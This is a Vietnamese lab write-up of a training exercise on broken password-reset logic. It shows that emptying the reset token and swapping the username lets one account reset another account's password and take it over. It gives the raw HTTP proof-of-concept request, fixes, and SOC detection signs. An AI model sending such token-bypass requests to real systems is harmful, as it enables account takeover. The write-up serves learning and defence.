# AUTH-03 · Lỗi logic đặt lại mật khẩu (Password reset broken logic)

[English](README.md) | **Tiếng Việt** · [Tóm tắt](summary.vi.md) · [Authentication](../README.md)

## Thông tin chung

- **Mã lab:** AUTH-03
- **Chủ đề:** Authentication
- **Độ khó:** Apprentice
- **Endpoints:** `POST /forgot-password`, `POST /login`, `GET /my-account`
- **Công cụ:** Burp Suite Professional (Repeater), Trình duyệt
- **Trạng thái:** Solved

## Phân tích kỹ thuật và bằng chứng

### 1. Kiểm tra luồng đặt lại mật khẩu chuẩn với token hợp lệ
Ghi nhận yêu cầu đổi mật khẩu của `wiener` trong Burp Repeater: `POST /forgot-password?temp-forgot-password-token=<token>` với `username=wiener`, `new-password-1=12345`, `new-password-2=12345` trả về `HTTP/2 302 Found` chuyển hướng về `/`.

![AUTH-03 Repeater Valid Token](evidence/AUTH-03-01-repeater-valid-token.png)

### 2. Xác nhận việc bỏ qua kiểm tra token
Xóa giá trị `temp-forgot-password-token` ở cả query string lẫn body và đổi mật khẩu của `wiener` sang `11111`, máy chủ vẫn trả về `HTTP/2 302 Found`.

![AUTH-03 Repeater Empty Token](evidence/AUTH-03-02-repeater-empty-token.png)

Kiểm tra trang tài khoản của `wiener` sau luồng đặt lại mật khẩu.

![AUTH-03 Wiener My Account](evidence/AUTH-03-03-wiener-my-account.png)

### 3. Đặt lại mật khẩu tài khoản nạn nhân và chiếm quyền
Giữ `temp-forgot-password-token=` rỗng ở cả URL lẫn body, đổi `username` thành `carlos` và đặt `new-password-1=11111` / `new-password-2=11111`. Máy chủ trả về `HTTP/2 302 Found` và cấp cookie `session` mới.

![AUTH-03 Repeater Carlos Reset](evidence/AUTH-03-04-repeater-carlos-reset.png)

Đăng nhập bằng `carlos` / `11111` thành công, truy cập `/my-account?id=carlos` và lab chuyển sang **Solved**.

![AUTH-03 Carlos Login](evidence/AUTH-03-05-carlos-login.png)

![AUTH-03 Carlos My Account Solved](evidence/AUTH-03-06-carlos-my-account-solved.png)

## Proof of Concept (đã ẩn session)

```http
POST /forgot-password?temp-forgot-password-token= HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<redacted-session>
Content-Type: application/x-www-form-urlencoded

temp-forgot-password-token=&username=carlos&new-password-1=11111&new-password-2=11111
```

```http
HTTP/2 302 Found
Location: /
Set-Cookie: session=<redacted-rotated-session>; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 0
```

## Khắc phục

1. **Xác thực token phía máy chủ:** Từ chối mọi yêu cầu có `temp-forgot-password-token` rỗng, hết hạn hoặc đã sử dụng trước khi cập nhật mật khẩu.
2. **Gắn token với tài khoản:** Xác định người dùng mục tiêu từ bản ghi token đã xác thực ở phía máy chủ, không lấy từ tham số `username` do client gửi.
3. **Thu hồi phiên & cảnh báo:** Hủy các phiên đang hoạt động sau khi đổi mật khẩu và gửi thông báo bảo mật cho chủ tài khoản.

## Phân tích SOC

- **SPL:** [spl/password-reset-bypass.spl](spl/password-reset-bypass.spl)
- **KQL:** [kql/password-reset-bypass.kql](kql/password-reset-bypass.kql)
- **Dấu hiệu nhận biết:** Các yêu cầu `POST /forgot-password` thiếu hoặc để rỗng `temp-forgot-password-token` trả về `HTTP 302`, nối tiếp bằng lượt đăng nhập thành công vào tài khoản khác.
- **Điểm mù log:** Nếu log web cắt bỏ query string hoặc không ghi tham số POST, sẽ khó phát hiện token rỗng nếu thiếu log từ WAF/reverse proxy.
